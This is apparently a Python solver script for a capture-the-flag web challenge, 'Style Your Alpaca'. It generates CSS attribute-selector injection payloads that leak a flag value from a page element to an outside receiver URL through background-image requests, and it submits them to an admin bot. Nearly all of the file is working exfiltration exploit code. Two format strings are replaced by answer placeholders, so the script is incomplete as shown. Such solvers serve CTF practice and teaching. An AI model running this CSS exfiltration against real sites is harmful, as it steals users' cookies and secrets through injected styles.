#!/usr/bin/env python3
"""Style Your Alpaca: CSS attribute-selector exfil of the FLAG cookie (rendered in span[data-flag]).
Usage:
  python3 -I style-your-alpaca.py WEB_URL BOT_URL RECEIVER_URL            # phase A: leak prefix/suffix/bigram sets
  python3 -I style-your-alpaca.py WEB_URL BOT_URL RECEIVER_URL KEYS_FILE  # phase B: derive candidates, leak exact match
KEYS_FILE: text containing the received query strings (any text with k=<KEY> tokens).
Each leaked key arrives as GET RECEIVER_URL?k=<KEY>. Keys: P:X first char, S:X last char, B:XY bigram, E:CAND exact.
Admin bot is involved. Pass --dry to only print the paths (no HTTP).
"""
import sys, re, json, itertools, string
from urllib.parse import quote
import urllib.request

A = string.ascii_uppercase

def build_css(recv, rules):
    # rules: list of (selector, key)
    sep = "&" if "?" in recv else "?"
    out, names = [], []
    for i, (sel, key) in enumerate(rules):
        out.append("%s{--a%d:url(%s%sk=%s)}" % (sel, i, recv, sep, key))
        names.append("var(--a%d,none)" % i)
    out.append("span.⟦answer:alpacahack-daily/files/style-your-a/style-your-alpaca-solver.py#1⟧" % ",".join(names))
    return "".join(out)

def phaseA_chunks(recv):
    first = [('[data-flag^="Alpaca{%s"]' % c, "P:" + c) for c in A] + \
            [('[data-flag$="%s}"]' % c, "S:" + c) for c in A]
    big = [("[data-flag*=%s%s]" % (a, b), "B:" + a + b) for a in A for b in A]
    chunks = []
    for lo, hi in (("A", "H"), ("I", "P"), ("Q", "Z")):
        part = [r for r in big if lo <= r[1][2] <= hi]
        chunks.append((first if lo == "A" else []) + part)
    return [build_css(recv, c) for c in chunks]

def candidates(keys):
    P = {k[2:] for k in keys if k.startswith("P:")}
    S = {k[2:] for k in keys if k.startswith("S:")}
    B = {k[2:] for k in keys if k.startswith("B:")}
    res = []
    def rec(s):
        if s[-1] in S:
            bs = {s[i:i+2] for i in range(len(s) - 1)}
            if bs == B:
                res.append(s)
        if len(s) == 6:
            return
        for b in B:
            if b[0] == s[-1]:
                rec(s + b[1])
    for p in P:
        rec(p)
    return sorted(set(res))

def post_report(bot, css):
    path = "?artwork=" + quote(css, safe="")
    print("path length", len(path), file=sys.stderr)
    req = urllib.request.Request(bot.rstrip("/") + "/api/report", data=json.dumps({"path": path}).encode(),
                                 headers={"Content-Type": "application/json"})
    return urllib.request.urlopen(req, timeout=60).read()

def main():
    args = [a for a in sys.argv[1:] if a != "--dry"]
    dry = "--dry" in sys.argv
    web, bot, recv = args[:3]
    if len(args) == 3:
        csss = phaseA_chunks(recv)
    else:
        txt = open(args[3]).read()
        keys = set(re.findall(r"k=([PSB]:[A-Z]{1,2})", txt))
        cands = candidates(keys)
        print("candidates:", cands, file=sys.stderr)
        if not cands:
            sys.exit("no candidates")
        rules = [('[data-flag="⟦answer:alpacahack-daily/files/style-your-a/style-your-alpaca-solver.py#2⟧"]' % c, "E:" + c) for c in cands]
        csss = [build_css(recv, rules)]
    for css in csss:
        if dry:
            print("?artwork=" + quote(css, safe=""))
        else:
            print(post_report(bot, css), file=sys.stderr)

if __name__ == "__main__":
    main()
